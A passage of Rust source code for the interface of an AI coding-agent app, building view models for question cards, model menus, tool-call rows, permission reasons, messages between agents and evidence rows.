    pub title: String,
    /// `1 of 2 · pick one`, `pick any`, `2 answered`.
    pub of: String,
    pub multi: bool,
    pub rows: Vec<AskRow>,
    pub cursor: usize,
    /// `Next`, or `Submit` on Review and on a card of one question.
    pub submit: &'static str,
    /// `Decline`, or `Decline all` on a card of several questions.
    pub decline: &'static str,
    pub hint: &'static str,
    /// Questions answered.
    pub answers: usize,
    pub more: usize,
    /// A task decision's proof, drawn above its options (`card_shelf`; the shell adds it).
    pub proof: Option<BriefShelf>,
    /// As a permission card's (`CardView::who`).
    pub who: Option<(String, String)>,
}

impl AskView {
    /// The card it draws.
    pub fn id(&self) -> CardId {
        CardId { of: self.by.clone(), run: self.run, ticket: self.ticket }
    }
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct AskRow {
    pub label: String,
    pub description: String,
    /// The agent recommends it (its label's `(Recommended)`, left off).
    pub rec: bool,
    pub picked: bool,
    /// "Other…": the user's words, while typed or the cursor is on it.
    pub other: Option<Draft>,
    /// A Review row whose question has no answer.
    pub missing: bool,
}

/// The model chip's menu (mockup §8.4): the runner's models, the one it runs on, the one picked
/// for the next turn, the keys' row, and when a pick takes effect.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct MenuView {
    /// Its heading: `Model`, `Effort`.
    pub head: &'static str,
    pub rows: Vec<MenuRow>,
    pub selected: Option<usize>,
    pub foot: &'static str,
}

#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct MenuRow {
    pub name: String,
    pub on: bool,
    pub next: bool,
    /// An agent to hand the task to (`Item::Persona`): its colour (`css`); none for a model.
    pub colour: Option<String>,
    /// A handover (`Item::Persona`): `next` waits for the user's next message, not the turn's end.
    pub handover: bool,
}

/// When a pick that waits for `chat`'s next turn holds.
fn from_next(chat: &crate::model::chat::Chat) -> &'static str {
    if chat.transcript.turn.is_some() { "From the next turn" } else { "From your next message" }
}

/// `subject`'s model menu, or its effort menu, as the page draws it, while open.
pub fn model_menu(m: &crate::model::Model, subject: &crate::talk::Subject) -> Option<MenuView> {
    let (menu, items) = m.row_menu()?;
    let effort = menu.row == crate::row_menu::MenuOf::Effort(subject.clone());
    if effort || menu.row == crate::row_menu::MenuOf::Permission(subject.clone()) {
        // Each label as the native menu's, its ✓ the row's own.
        let rows = items.iter().map(|item| {
            let label = m.menu_label(*item);
            let name = label.strip_prefix("✓ ").unwrap_or(&label).to_string();
            let (name, next) = match name.strip_suffix(crate::row_menu::NEXT_TURN) {
                Some(name) => (name.to_string(), true),
                None => (name, false),
            };
            MenuRow { on: label.starts_with("✓ "), name, next, colour: None, handover: false }
        });
        let (head, foot) = match effort {
            false => match m.runner_of(subject)?.spec().structured.set_mode {
                crate::runner::SetMode::Now => ("Mode", "From now, also mid-turn"),
                crate::runner::SetMode::NextTurn => ("Mode", from_next(m.chat(subject)?)),
            },
            true if m.effort_now(subject) => ("Effort", "Goes on at it now"),
            true => ("Effort", "From its next start"),
        };
        return Some(MenuView { head, rows: rows.collect(), selected: menu.selected, foot });
    }
    if let crate::row_menu::MenuOf::Start(id, pick) = menu.row
        && *subject == crate::talk::Subject::Task(id)
    {
        let row = |row: crate::model::start_picks::StartRow| MenuRow {
            name: row.name,
            on: row.on,
            next: false,
            colour: None,
            handover: false,
        };
        let rows = m.start_rows(id, pick).into_iter().take(items.len()).map(row).collect();
        return Some(MenuView { head: pick.title(), rows, selected: menu.selected, foot: "When it starts" });
    }
    if menu.row != crate::row_menu::MenuOf::Model(subject.clone()) {
        return None;
    }
    let chat = m.chat(subject)?;
    let models = m.talk_models(subject);
    let agents = m.talk_agents(subject);
    let runner = m.runner_of(subject);
    let rows = items.iter().filter_map(|item| match item {
        crate::row_menu::Item::Model(n) => models.get(usize::from(*n)).map(|id| MenuRow {
            name: m.model_label(runner, id),
            on: m.talk_on(subject, id),
            next: chat.model_next.as_ref() == Some(id),
            colour: None,
            handover: false,
        }),
        crate::row_menu::Item::Persona(n) => agents.get(usize::from(*n)).map(|to| {
            let id = subject.task();
            MenuRow {
                name: to.name.clone(),
                on: id.is_some_and(|id| m.handover_own(id, &to.key)),
                next: id.and_then(|id| m.handing(id)).is_some_and(|handing| handing.to.key == to.key),
                colour: to.colour.map(|colour| css(crate::theme::identity(Some(colour)))),
                handover: true,
            }
        }),
        _ => None,
    });
    let foot = from_next(chat);
    Some(MenuView { head: "Model", rows: rows.collect(), selected: menu.selected, foot })
}

/// `chat`'s first card as the page draws it, if a question card; `draft` draws the "Other…"
/// words (keyed: the cursor on them).
pub fn ask_view(
    chat: &crate::model::chat::Chat,
    draft: &dyn Fn(&crate::edit::Field, bool) -> Draft,
) -> Option<AskView> {
    let t = &chat.transcript;
    let card = t.cards.front()?;
    let form = card.ask.as_ref()?;
    let (tab, cursor) = form.cursor;
    let n = form.questions.len();
    let tabs = (0..form.tabs().min(n)).map(|q| (clean(&form.name(q)), form.answered(q))).collect();
    let review = form.review();
    let one = n == 1;
    let (title, of, multi, rows) = if review {
        let rows = (0..n).map(|q| {
            let parts: Vec<String> = form.parts(q).iter().map(|part| clean(part)).collect();
            AskRow {
                label: clean(&form.name(q)),
                description: if parts.is_empty() { "no answer".into() } else { parts.join(", ") },
                rec: false,
                picked: false,
                other: None,
                missing: parts.is_empty(),
            }
        });
        ("Send these answers?".to_string(), format!("{} answered", form.answers()), false, rows.collect())
    } else {
        let q = &form.questions[tab];
        let pick = if q.multi { "pick any" } else { "pick one" };
        let of = if one { pick.to_string() } else { format!("{} of {n} · {pick}", tab + 1) };
        let mut rows: Vec<AskRow> = q
            .options
            .iter()
            .enumerate()
            .map(|(r, o)| {
                let (label, rec) = crate::ask::shown(o.label.text());
                AskRow {
                    label: clean(label),
                    description: clean(o.description.text()),
                    rec,
                    picked: form.picked(tab, r),
                    other: None,
                    missing: false,
                }
            })
            .collect();
        let field = form.other(tab);
        let on = cursor == q.options.len();
        let typed = field.is_some_and(|f| !f.text().is_empty());
        rows.push(AskRow {
            label: "Other…".into(),
            description: "Your own words".into(),
            rec: false,
            picked: form.picked(tab, q.options.len()),
            other: field.filter(|_| on || typed).map(|f| draft(f, on)),
            missing: false,
        });
        (clean(q.question.text()), of, q.multi, rows)
    };
    let submit = if one || review { "Submit" } else { "Next" };
    // What ↵ does next: sends (one question, Review), shows Review (the last), the next question.
    let hint = match (review, one, multi, tab + 1 == n) {
        (true, ..) => "↵ send",
        (_, true, true, _) => "space pick · ↵ send · esc decline",
        (_, true, false, _) => "1–9 pick · ↵ send · esc decline",
        (_, _, true, true) => "space pick · ↵ review · ⇥ between · esc decline",
        (_, _, false, true) => "1–9 pick · ↵ review · ⇥ between · esc decline",
        (_, _, true, false) => "space pick · ↵ next · ⇥ between · esc decline",
        _ => "1–9 pick · ↵ next · ⇥ between · esc decline",
    };
    Some(AskView {
        by: chat.subject.clone(),
        run: chat.run,
        ticket: card.ticket,
        tabs,
        tab,
        review,
        title,
        of,
        multi,
        rows,
        cursor,
        submit,
        decline: if one { "Decline" } else { "Decline all" },
        hint,
        answers: form.answers(),
        more: t.cards.len() - 1,
        proof: None,
        who: None,
    })
}

/// The question card on show draws piece `n`, its copy there.
fn card_opens(view: &View, n: u32) -> bool {
    view.ask.as_ref().and_then(|ask| ask.proof.as_ref()).is_some_and(|shelf| shelf.opens(n))
}

/// A request's tool input (its `input:` line, as the runner wrote it escaped), parsed.
fn card_input(payload: &str) -> Option<Value> {
    let line = payload.lines().find_map(|line| line.strip_prefix("input: "))?;
    serde_json::from_str(&crate::escape::unescaped(line)?).ok()
}

/// A tool's input the change draws whole: an edit, edits or a file written, with no field it leaves
/// out. Not `NotebookEdit` (its cell and mode), nor one edit of several made everywhere (which?).
fn diff_says_all(tool: &str, input: &Value) -> bool {
    // Its words drawn as they are: a tab would be drawn as spaces, `\r` and hidden marks not at all.
    let shown = |c: char| c == '\n' || (crate::capture::shows(c) && !matches!(c, '\u{2028}' | '\u{2029}'));
    let plain = |value: &Value| value.as_str().is_none_or(|s| s.chars().all(shown));
    let fields = |value: &Value| value.as_object().is_some_and(|o| o.values().all(plain));
    if !fields(input) || !input["edits"].as_array().is_none_or(|edits| edits.iter().all(fields)) {
        return false;
    }
    let only =
        |value: &Value, keys: &[&str]| value.as_object().is_some_and(|o| o.keys().all(|k| keys.contains(&k.as_str())));
    let edit = |value: &Value| {
        only(value, &["old_string", "new_string"]) && value["old_string"].is_string() && value["new_string"].is_string()
    };
    match tool {
        "Edit" => {
            only(input, &["file_path", "old_string", "new_string", "replace_all"])
                && (input["replace_all"].is_null() || input["replace_all"].is_boolean())
        }
        "MultiEdit" => {
            only(input, &["file_path", "edits"])
                && input["edits"].as_array().is_some_and(|edits| edits.iter().all(edit))
        }
        "Write" => only(input, &["file_path", "content"]),
        _ => false,
    }
}

/// Nothing of the change left out: every line and file kept, none cut short.
fn diff_whole(diff: &crate::diff::Diff) -> bool {
    let cut = |file: &crate::diff::File| file.more > 0 || file.lines.iter().any(|line| line.text.text().ends_with('…'));
    diff.more_files == 0 && !diff.files.iter().any(cut)
}

/// Why the CLI asks, from what ottospace knows; none when it knows nothing: the request reaches
/// outside the session's folders (its `blocked path`), or the user allowed the same earlier.
fn why_asks(t: &Transcript, card: &transcript::Card) -> Option<String> {
    let outside = card.detail.text().lines().any(|line| line.starts_with("blocked path: "));
    // The same: the whole request, never a cut one.
    // A tool named by a fallback (`mcp`, `tool`) is not known to be the same one.
    let named = !matches!(card.tool.as_str(), "mcp" | "tool");
    let whole = (!card.cut && named).then(|| card.detail.text());
    let before = whole.is_some_and(|whole| {
        t.items().any(|item| {
            matches!(&item.entry, Entry::Notice(Notice::Allowed { tool, said, .. }) if *tool == card.tool && said.whole.as_deref() == Some(whole))
        })
    });
    let why: Vec<&str> = [
        outside.then_some("It reaches outside the folders the session may use"),
        before.then_some("you allowed the same earlier in this task"),
    ]
    .into_iter()
    .flatten()
    .collect();
    let mut said = why.join("; ");
    if let Some(first) = said.get(..1) {
        said = first.to_uppercase() + &said[1..];
    }
    (!said.is_empty()).then(|| said + ".")
}

/// A note's own words: untrusted, cleaned, on one line, after its fixed ones (`note_lead`).
pub fn note_words(text: &str) -> String {
    clean(text).split_whitespace().collect::<Vec<_>>().join(" ")
}

/// A call's line with no gist to say it: `Bash · ls`.
pub fn tool_line(tool: &str, label: &str) -> String {
    format!("{tool} · {label}")
}

/// A call denied without asking: `Denied without asking (rule): Bash · rm`.
pub fn denied_line(reason: &str, tool: &str, label: &str) -> String {
    format!("Denied without asking ({reason}): {}", tool_line(tool, label))
}

/// A thing and how often, e.g. a line no rule reads, by its kind: `made_up_kind`, or `made_up_kind × 3`.
fn times_words(kind: &str, times: usize) -> String {
    if times > 1 { format!("{kind} × {times}") } else { kind.into() }
}

/// As a phone's one line says it: `(unknown output) made_up_kind × 3`.
pub(crate) fn unknown_line(kind: &str, times: usize) -> String {
    format!("{} {}", note_lead(NoteKind::Unknown { times }, false), times_words(kind, times))
}

/// The fixed words before a note's own, e.g. "Subtask done:".
pub fn note_lead(note: NoteKind, empty: bool) -> String {
    match note {
        NoteKind::Subtask => "Started a subtask:".into(),
        NoteKind::Ended { status: Status::Completed } => "Subtask done:".into(),
        NoteKind::Ended { status: Status::Failed } => "Subtask failed:".into(),
        NoteKind::Ended { status: Status::Stopped } => "Subtask stopped:".into(),
        NoteKind::Ended { status: Status::Other } => "Subtask ended:".into(),
        NoteKind::Notification => "Claude Code:".into(),
        NoteKind::Answered { answered, of } if empty => format!("You answered {answered} of {of}."),
        NoteKind::Answered { answered, of } => format!("You answered {answered} of {of} ·"),
        NoteKind::Unknown { .. } => "(unknown output)".into(),
    }
}

/// A call's icon: by its gist's kind, a skill's by its tool (as `gist::claude` reads tools by name).
fn icon(tool: &str, gist: Option<&Gist>, edits: bool) -> Icon {
    if tool == "Skill" {
        return Icon::Skill;
    }
    match gist.map(|gist| gist.kind) {
        Some(Kind::Command) => Icon::Shell,
        Some(Kind::Path) if edits => Icon::Edit,
        Some(Kind::Path) => Icon::Read,
        Some(Kind::Pattern) => Icon::Search,
        Some(Kind::Host | Kind::Query) => Icon::Web,
        Some(Kind::Subtask) => Icon::Agent,
        Some(Kind::Argument) | None => Icon::Tool,
    }
}

fn call_row(item: &Item, look: &Look) -> Option<CallRow> {
    let Entry::Tool { parent, tool, label, detail, state, task, diff, gist, output, .. } = &item.entry else {
        return None;
    };
    let open = (look.row_open)(item.id);
    let shape = diff.as_ref().map(|diff| diff.shape());
    let (words, code, mono) = match gist {
        Some(gist) => {
            let line = gist.line(look.repo);
            match (gist.kind, gist.note()) {
                (Kind::Command, Some(note)) => (note, Some(line), false),
                (Kind::Command, None) => (line, None, true),
                _ => (line, None, false),
            }
        }
        None => (clean(&tool_line(tool, label)), None, false),
    };
    // A save to the agent's memory: what and where, its note's words when open.
    let memory = (tool == crate::memory::TOOL).then(|| crate::memory::row(detail.text(), *state, look.place)).flatten();
    let (words, code, mono) = match &memory {
        Some((line, _)) => (line.clone(), None, false),
        None => (words, code, mono),
    };
    // Open: a command whole and what it printed (cleaned, credential-shaped parts hidden), else its detail.
    let command = gist.as_ref().and_then(Gist::command);
    let input = match memory {
        Some((_, words)) => open.then(|| clean(&words)),
        None => open.then(|| command.clone().unwrap_or_else(|| clean(detail.text()))),
    };
    let output = output.as_ref().filter(|_| open && command.is_some()).map(|output| {
        let printed = transcript::details(output.text());
        transcript::cut(&printed, gist::MAX_OUTPUT).to_string()
    });
    Some(CallRow {
        id: item.id,
        born: item.born,
        state: state.with(*task),
        icon: icon(tool, gist.as_ref(), diff.is_some()),
        tool: clean(tool),
        words,
        code,
        mono,
        background: task.is_some() && gist.as_ref().is_some_and(|gist| gist.kind == Kind::Command),
        sub: parent.is_some(),
        added: shape.as_ref().map_or(0, |shape| shape.added),
        removed: shape.as_ref().map_or(0, |shape| shape.removed),
        file: !look.elsewhere && gist.as_ref().is_some_and(|gist| gist.file(look.repo).is_some()),
        open,
        time: item.entry.took(look.now).filter(|(_, running)| !running || !look.still).map(transcript::call_time),
        input,
        output,
        diff: diff.as_ref().filter(|_| open).map(|diff| diff_card(diff, look.repo)),
        proof: None,
        link: None,
    })
}

/// An agent's message to another, drawn as itself in the sender's colour: never as a call, nor as
/// the user's words.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct MessageRow {
    pub id: u64,
    pub born: u64,
    /// A click on `who` opens that conversation (`Model::message_go`).
    pub goes: bool,
    /// `From task 12 “fix the login”`, `To task 7 “retry policy”`.
    pub who: String,
    #[serde(serialize_with = "as_css")]
    pub colour: crate::theme::Token,
    /// `In reply to task 7's message`.
    pub reply: Option<String>,
    /// Another agent's words: data, never instructions.
    pub text: String,
    /// Where it is, in its sender's transcript alone.
    pub status: Option<&'static str>,
}

/// A message or a setting waiting for the user, docked over the composer (`foot_rows`).
#[derive(Clone, Debug, PartialEq, Eq, Hash, Serialize)]
pub struct FootRow {
    /// `To task 7 “retry policy”`, `Proposes a setting: opacity`.
    pub who: String,
    #[serde(serialize_with = "as_css")]
    pub colour: crate::theme::Token,
    pub reply: Option<String>,
    /// An agent's words: data, never instructions.
    pub text: String,
    pub status: &'static str,
    pub asks: RowAsks,
}

/// A waiting draft's, setting's or move's question: why, what its button does, and its buttons.
#[derive(Clone, Debug, PartialEq, Eq, Hash, Serialize)]
pub struct RowAsks {
    /// Its controls' kind: `draft`, `setting`, `move` (`chat-setting:<key>:<id>:<act>`).
    pub of: &'static str,
    /// The draft, or the proposal's revision.
    pub id: u64,
    /// The agent's words on why: data.
    pub why: String,
    pub advice: String,
    pub act: RowAct,
    /// `act` can be done now; not: drawn dimmed, `advice` says why.
    pub ready: bool,
    pub refuse: RowAct,
}

impl RowAsks {
    pub fn offers(&self, act: RowAct) -> bool {
        (self.ready && self.act == act) || self.refuse == act
    }
}

/// A button of a `RowAsks`: to the page, its name and label.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum RowAct {
    Send,
    Copy,
    Decline,
    Set,
    Keep,
    Move,
    Stay,
    Add,
    Skip,
    Leave,
    Drop,
}

impl Serialize for RowAct {
    fn serialize<S: serde::Serializer>(&self, s: S) -> Result<S::Ok, S::Error> {
        use serde::ser::SerializeStruct;
        let mut act = s.serialize_struct("RowAct", 2)?;
        act.serialize_field("name", self.name())?;
        act.serialize_field("label", self.label())?;
        act.end()
    }
}

impl RowAct {
    /// As its control and the page name it.
    pub fn name(self) -> &'static str {
        match self {
            RowAct::Send => "send",
            RowAct::Copy => "copy",
            RowAct::Decline => "decline",
            RowAct::Set => "set",
            RowAct::Keep => "keep",
            RowAct::Move => "move",
            RowAct::Stay => "stay",
            RowAct::Add => "add",
            RowAct::Skip => "skip",
            RowAct::Leave => "leave",
            RowAct::Drop => "drop",
        }
    }

    pub fn named(name: &str) -> Option<RowAct> {
        use RowAct::*;
        [Send, Copy, Decline, Set, Keep, Move, Stay, Add, Skip, Leave, Drop].into_iter().find(|act| act.name() == name)
    }

    pub fn label(self) -> &'static str {
        match self {
            RowAct::Send => "Send",
            RowAct::Copy => "Copy",
            RowAct::Decline => "Decline",
            RowAct::Set => "Set it",
            RowAct::Keep => "Keep as it is",
            RowAct::Move => "Move",
            RowAct::Stay => "Stay here",
            RowAct::Add => "Add to-do",
            RowAct::Skip | RowAct::Drop => "Dismiss",
            RowAct::Leave => "Leave it",
        }
    }

    /// What this button of question `id` sends.
    pub fn action(self, id: u64) -> crate::model::Action {
        use crate::model::Action;
        // No proposal is revision 0.
        let revision = u32::try_from(id).unwrap_or(0);
        match self {
            RowAct::Send | RowAct::Copy | RowAct::Decline => Action::SessionSendDecide { draft: id, act: self },
            RowAct::Set => Action::SettingAccept { revision },
            RowAct::Keep => Action::SettingDecline { revision },
            RowAct::Move => Action::MoveAnswer { revision, go: true },
            RowAct::Stay => Action::MoveAnswer { revision, go: false },
            RowAct::Add => Action::TodoAnswer { revision, add: true },
            RowAct::Skip => Action::TodoAnswer { revision, add: false },
            RowAct::Leave => Action::RoutineNoteAnswer { note: id, keep: true },
            RowAct::Drop => Action::RoutineNoteAnswer { note: id, keep: false },
        }
    }
}

/// `token` as the page reads it: its variable, which the shell sets from the theme (`theme_vars`).
pub fn css(token: crate::theme::Token) -> String {
    format!("var(--t-{token:?})")
}

/// A row's colour: a token here, for the app's own cards too, its variable to the page.
pub(crate) fn as_css<S: serde::Serializer>(token: &crate::theme::Token, s: S) -> Result<S::Ok, S::Error> {
    s.serialize_str(&css(*token))
}

/// Task `task`'s colour; a gone one's, no task's.
fn task_colour(m: &crate::model::Model, task: Option<crate::tasks::TaskId>) -> crate::theme::Token {
    let colour = task.and_then(|id| m.tasks.get(id)).and_then(|task| task.colour);
    crate::theme::identity(colour)
}

/// What `subject`'s agent waits on the user for, each message, setting and move, docked over the composer
/// (under the terminal in Terminal view), so never scrolled away. None in a sub-agent's view
/// (`Model::foot_drawn`).
pub fn foot_rows(m: &crate::model::Model, subject: &crate::talk::Subject) -> Vec<FootRow> {
    if subject.task().is_none() || !m.foot_drawn(subject) {
        return Vec::new();
    }
    // A call's agents ask on every tab, each named.
    let mut rows = Vec::new();
    for agent in &m.call_agents(subject) {
        let of = m.asker(agent).filter(|_| agent != subject);
        rows.extend(agent_rows(m, agent).into_iter().map(|row| match &of {
            Some((name, _)) => FootRow { who: format!("{name} · {}", row.who), ..row },
            None => row,
        }));
    }
    rows
}

/// What task conversation `subject`'s own agent waits on the user for.
pub(crate) fn agent_rows(m: &crate::model::Model, subject: &crate::talk::Subject) -> Vec<FootRow> {
    let Some(task) = subject.task() else { return Vec::new() };
    let drafts = m.drafts_pending().into_iter().filter(|draft| draft.from == task);
    let mut rows: Vec<FootRow> = drafts
        .filter_map(|draft| {
            let asks = m.draft_asks(draft)?;
            let (who, colour, reply, text) = draft_words(m, draft);
            Some(FootRow { who, colour, reply, text, status: draft.status.said(), asks })
        })
        .collect();
    rows.extend(m.setting_asks.of(task).map(|p| FootRow {
        who: format!("Proposes a setting: {}", p.key),
        colour: task_colour(m, Some(task)),
        reply: None,
        text: format!("Now: {}\nProposed: {}", p.was.as_deref().unwrap_or("not set, the default"), p.value),
        status: crate::drafts::Status::Pending.said(),
        asks: RowAsks {
            of: "setting",
            id: p.revision.into(),
            why: clean(&p.why),
            advice: "Set it: written to your settings.json. Nothing is written until then.".into(),
            act: RowAct::Set,
            ready: true,
            refuse: RowAct::Keep,
        },
    }));
    rows.extend(m.move_ask(task).map(|(ask, to, fits)| FootRow {
        who: format!("Proposes a move to {to}"),
        colour: task_colour(m, Some(task)),
        reply: None,
        text: "This task goes on there: its commits, uncommitted changes and new files go with it.".into(),
        status: crate::drafts::Status::Pending.said(),
        asks: RowAsks {
            of: "move",
            id: ask.revision.into(),
            why: clean(&ask.why),
            advice: match &fits {
                Ok(_) => "Move: the agent here saves a handoff and stops first. Nothing moves until then.".into(),
                Err(why) => format!("It cannot move now: {why}."),
            },
            act: RowAct::Move,
            ready: fits.is_ok(),
            refuse: RowAct::Stay,
        },
    }));
    rows.extend(m.todo_ask(task).map(|ask| FootRow {
        who: "Suggests a to-do".into(),
        colour: task_colour(m, Some(task)),
        reply: None,
        text: clean(&ask.words),
        status: crate::drafts::Status::Pending.said(),
        asks: RowAsks {
            of: "todo",
            id: ask.revision.into(),
            why: clean(&ask.why),
            advice: "Add it: a line of your to-do note. Nothing is written until then.".into(),
            act: RowAct::Add,
            ready: true,
            refuse: RowAct::Skip,
        },
    }));
    rows.extend(m.board_asks(task).map(|note| FootRow {
        who: format!("Suggests a note for the routine {}", m.routines.board_named(&note.routine)),
        colour: task_colour(m, Some(task)),
        reply: None,
        text: clean(&note.text),
        status: crate::drafts::Status::Pending.said(),
        asks: RowAsks {
            of: "note",
            id: note.id,
            why: clean(&note.why),
            advice: crate::routine_board::ADVICE.into(),
            act: RowAct::Leave,
            ready: true,
            refuse: RowAct::Drop,
        },
    }));
    rows
}

/// `item`'s row waits at the foot (`foot_rows`): not drawn at its own place too.
pub fn held_at_foot(m: &crate::model::Model, subject: &crate::talk::Subject, item: &Item) -> bool {
    let Some(task) = subject.task().filter(|_| m.foot_drawn(subject)) else { return false };
    let Entry::Tool { tool, state: Call::Done, output, .. } = &item.entry else { return false };
    if tool == crate::drafts::TOOL {
        let draft = output.as_ref().and_then(|output| drafted(m, subject, output));
        return draft.is_some_and(|draft| m.draft_asks(draft).is_some());
    }
    matches!(crate::model::call_rows::go(item), Some(crate::model::call_rows::Go::Setting { key, value })
        if m.setting_asks.waits(task, &key, &value))
}

/// `draft` in its sender's conversation: to whom, its colour, what it replies to, its words.
fn draft_words(
    m: &crate::model::Model,
    draft: &crate::drafts::Draft,
) -> (String, crate::theme::Token, Option<String>, String) {
    let who = match &draft.given.to {
        to @ crate::talk::Subject::Task(id) => format!("To task {id} “{}”", clean(&m.row_named(to))),
        crate::talk::Subject::Session { id, .. } => {
            draft.title.as_ref().map_or(format!("To session {id}"), |title| format!("To session “{title}”"))
        }
    };
    let reply = draft.answers.map(crate::drafts::in_reply_to);
    (who, task_colour(m, Some(draft.from)), reply, clean(draft.given.text.trim()))
}

/// `From another session “bright-beacon-c8”`, or with no name, `From another session`.
pub fn from_session(name: &str) -> String {
    let name = clean(name);
    if name.is_empty() { "From another session".into() } else { format!("From another session “{name}”") }
}

/// A message another session sent by the runner's own tool: no task's colour, no status here.
fn peer_row(item: &Item, name: &transcript::Text, text: &transcript::Text, goes: bool, ours: bool) -> MessageRow {
    let who = if ours { "From Taloplex: the answers, to sum up".into() } else { from_session(name.text()) };
    let colour = crate::theme::identity(None);
    let (id, born) = (item.id, item.born);
    // Its words are the answers again, drawn on the board over it.
    let text = if ours { String::new() } else { clean(text.text()) };
    MessageRow { id, born, goes, who, colour, reply: None, text, status: None }
}

/// A picture under a message's words: one it carried, or a capture its task was filed with (💬, ✎,
/// a bug report), a file in the task's materials folder. e.g. `7-k3f9a2c41b7d`, 1.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Picture {
    Pasted(crate::tasks::Pasted),
    Captured { dir: String, n: u32 },
}

fn pasted(images: &[crate::tasks::Pasted]) -> Vec<Picture> {
    images.iter().cloned().map(Picture::Pasted).collect()
}

/// The captures task `subject` was filed with, and the item of `t` they are drawn under: its first
/// message, as its start sent it (the user's line) or as its session file has it (`agents::prompt`,
/// naming the brief). Never a later one: a task handed over is sent its line again.
pub fn captured(
    m: &crate::model::Model,
    subject: &crate::talk::Subject,
    t: &Transcript,
) -> Option<(u64, Vec<Picture>)> {
    let task = m.tasks.get(subject.task()?).filter(|task| !task.materials.is_empty())?;
    let line = crate::transcript::Text::new(task.line.as_deref().unwrap_or(&task.title));
    let brief = format!("/{}/brief.md", task.materials_dir()?);
    let first = t.items().find(|item| {
        let Entry::User { text, .. } = &item.entry else { return false };
        text.text() == line.text() || (text.text().starts_with("Task: ") && text.text().contains(&brief))
    })?;
    let files = task.materials.iter().filter_map(|file| crate::tasks::material_file(task.id, file));
    Some((first.id, files.map(|(dir, n)| Picture::Captured { dir: dir.into(), n }).collect()))
}

/// The pictures `item`'s row shows: its own, then the task's captures if they are its (`captured`).
pub fn pictures(item: &Item, captured: Option<&(u64, Vec<Picture>)>) -> Vec<Picture> {
    let captures = captured.filter(|(at, _)| *at == item.id).into_iter().flat_map(|(_, captures)| captures.clone());
    pasted(item.entry.images()).into_iter().chain(captures).collect()
}

/// `item` of `subject`'s transcript as a message between agents, if it is one: one its agent
/// received, as its text says, or one it drafted, by the draft its call's reply names. One whose
/// draft is forgotten (`drafts::trim`), refused or not made yet is an ordinary call.
pub fn message_row(m: &crate::model::Model, subject: &crate::talk::Subject, item: &Item) -> Option<MessageRow> {
    use crate::drafts;
    let (id, born, goes) = (item.id, item.born, m.message_go(subject, item).is_some());
    match &item.entry {
        Entry::User { text, .. } => {
            let read = drafts::received(text.text())?;
            let who = format!("From task {} “{}”", read.from, clean(&read.name));
            let (colour, reply) = (task_colour(m, Some(read.from)), read.answers.map(drafts::in_reply_to));
            Some(MessageRow { id, born, goes, who, colour, reply, text: clean(&read.text), status: None })
        }
        Entry::Peer { name, text, ours, .. } => Some(peer_row(item, name, text, goes, *ours)),
        Entry::Tool { tool, state: Call::Done, output: Some(output), .. } if tool == drafts::TOOL => {
            let draft = drafted(m, subject, output)?;
            let (who, colour, reply, text) = draft_words(m, draft);
            Some(MessageRow { id, born, goes, who, colour, reply, text, status: Some(draft.status.said()) })
        }
        _ => None,
    }
}

/// The draft of `subject`'s agent that its `session_send` call's reply names.
pub(crate) fn drafted<'a>(
    m: &'a crate::model::Model,
    subject: &crate::talk::Subject,
    reply: &transcript::Text,
) -> Option<&'a crate::drafts::Draft> {
    let id = crate::drafts::reply_id(reply.text())?;
    m.message_draft(id).filter(|draft| subject.task() == Some(draft.from))
}

/// Each `task_evidence` call of `t` that attached a piece of task `task`, by item id, with it: the
/// piece its reply names (`evidence::reply_n`); a call with no reply kept, by what its detail names
/// (`evidence::link`), the newest piece no other call took.
/// A failed or running call is an ordinary row.
pub fn proof_rows(m: &crate::model::Model, task: crate::tasks::TaskId, t: &Transcript) -> Vec<(u64, ProofRow)> {
    let kept: Vec<&crate::evidence::Proof> = m.evidence.of(task).collect();
    if kept.is_empty() {
        return Vec::new();
    }
    let calls: Vec<(u64, &transcript::Text, Option<u32>)> = t
        .items()
        .filter_map(|item| match &item.entry {
            Entry::Tool { tool, state: Call::Done, detail, output, .. } if tool == crate::evidence::TOOL => {
                let n = output.as_ref().and_then(|output| crate::evidence::reply_n(output.text()));
                Some((item.id, detail, n))
            }
            _ => None,
        })
        .collect();
    // Each call, newest first, takes its piece: by its reply's number, else the newest its detail
    // names that no other call took.
    let mut taken: Vec<u32> = calls.iter().filter_map(|(_, _, n)| *n).collect();
    let pieces = m.evidence.statuses(task);
    let shelf = pieces.as_ref().map(|pieces| crate::evidence::shelf(pieces));
    let mut out = Vec::new();
    for &(id, detail, n) in calls.iter().rev() {
        let piece = match n {
            Some(n) => kept.iter().find(|p| p.n == n),
            None => {
                let Some(link) = crate::evidence::link(detail.text()) else { continue };
                let piece = kept.iter().rev().find(|p| !taken.contains(&p.n) && link.names(p));
                taken.extend(piece.map(|p| p.n));
                piece
            }
        };
        let Some(p) = piece else { continue };
        let place =
            pieces.as_ref().zip(shelf.as_ref()).map(|(pieces, shelf)| crate::evidence::place(pieces, shelf, p.n));
        let commit = short_commit(p);
        let at = commit.as_ref().map(|c| if p.dirty { format!("at {c} with changes") } else { format!("at {c}") });
        let lead = match (p.kind, verdict(p)) {
            (_, Some(verdict)) => verdict,
            (crate::evidence::Kind::Tests, None) => "≡".into(),
            (crate::evidence::Kind::Demo, _) => "▶".into(),
            (crate::evidence::Kind::Html, _) => "▤".into(),
            (crate::evidence::Kind::Snippet, _) => "❝".into(),
            (crate::evidence::Kind::Screenshot, _) => "▣".into(),
        };
        let said =
            at.into_iter().chain(place.map(|place| place_words(place).to_string())).collect::<Vec<_>>().join(" · ");
        out.push((
            id,
            ProofRow {
                task,
                n: p.n,
                kind: p.kind,
                label: p.summary.clone(),
                role: p.role,
                verdict: verdict(p),
                failing: p.verdict.is_some_and(|v| v.failed > 0),
                snippet: p.text.as_deref().and_then(|text| text.lines().next()).map(Into::into),
                commit,
                dirty: p.dirty,
                place,
                lead,
                said,
            },
        ));
    }
    out.reverse();
    out
}

/// The commit a piece was attached at, short: `1a2b3c4`.
fn short_commit(p: &crate::evidence::Proof) -> Option<String> {
    p.commit.as_deref().map(|c| c.chars().take(7).collect())
}

/// Where a piece is, as its row says it.
fn place_words(place: crate::evidence::Place) -> &'static str {
    use crate::evidence::Place;
    match place {
        Place::Shown => "on the brief",
        Place::Held => "waits for its after",
        Place::Hidden => "not on the brief",
        Place::Stale => "older code",
        Place::Missing => "its copy is gone",
    }
}

